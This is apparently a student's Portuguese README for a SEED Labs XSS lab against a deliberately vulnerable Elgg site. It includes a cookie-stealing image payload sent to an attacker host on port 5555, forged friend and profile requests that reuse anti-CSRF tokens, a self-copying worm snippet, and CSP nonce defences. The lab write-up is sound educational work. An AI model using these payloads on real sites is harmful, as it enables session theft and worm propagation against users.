# 02 · Cross-Site Scripting (XSS)

**Relatório completo:** [relatorio.pdf](relatorio.pdf) · **Enunciado:** [SEED Labs – XSS](https://seedsecuritylabs.org/Labs_20.04/Web/Web_XSS_Elgg/)

O alvo é a rede social **Elgg**, com a sanitização de entrada desligada. Os payloads foram inseridos no campo *About Me* do atacante (Samy) e executados no navegador de quem visitasse o perfil.

## Ataques

| Task | Ataque | Técnica |
|------|--------|---------|
| 1 | XSS armazenado | `<script>alert('XSS');</script>` |
| 2 | Exibir o cookie de sessão | `alert(document.cookie)` |
| 3 | **Roubo de cookie** sem a vítima perceber | `<img src=http://atacante:5555?c=...document.cookie>` com o netcat escutando na porta 5555 |
| 4 | Adicionar Samy como amigo da vítima | `XMLHttpRequest` GET para `/action/friends/add`, reaproveitando os tokens anti-CSRF (`elgg.security.token`) |
| 5 | Alterar o perfil da vítima | POST forjado para `/action/profile/edit`, com checagem de GUID para não sobrescrever o próprio payload |
| 6 | **Worm auto-propagável** | O script lê a si mesmo via `innerHTML` e se copia para o perfil de cada vítima. Cadeia verificada: Samy → Alice → Boby |

Trecho do worm:

```js
var hTag = '<script id="worm" type="text/javascript">';
var js   = document.getElementById('worm').innerHTML;
var tTag = '</' + 'script>';
var worm = encodeURIComponent(hTag + js + tTag);
// POST para /action/profile/edit com description = "Samy is my Hero" + worm
```

## Contramedida: Content Security Policy (Task 7)

Comparei três sites: sem CSP, com CSP no Apache e com CSP no PHP usando *nonce*. Depois ajustei as políticas para liberar só as origens e os nonces desejados:

```
# Apache (example32b)
script-src 'self' *.example60.com *.example70.com

# PHP (example32c)
script-src 'self' 'nonce-111-111-111' 'nonce-222-222-222' *.example60.com *.example70.com
```

O script inline sem nonce continuou bloqueado em todas as configurações. Isso é o esperado: mesmo que um atacante consiga injetar código, o navegador se recusa a executá-lo.

## Aprendizados

- Tokens anti-CSRF não protegem contra XSS, porque o script roda na mesma origem e consegue lê-los.
- Um XSS armazenado pode virar um worm que se propaga sem nenhuma ação do atacante.
- CSP com nonces, junto com sanitização de entrada e *output encoding*, é a defesa em profundidade recomendada.
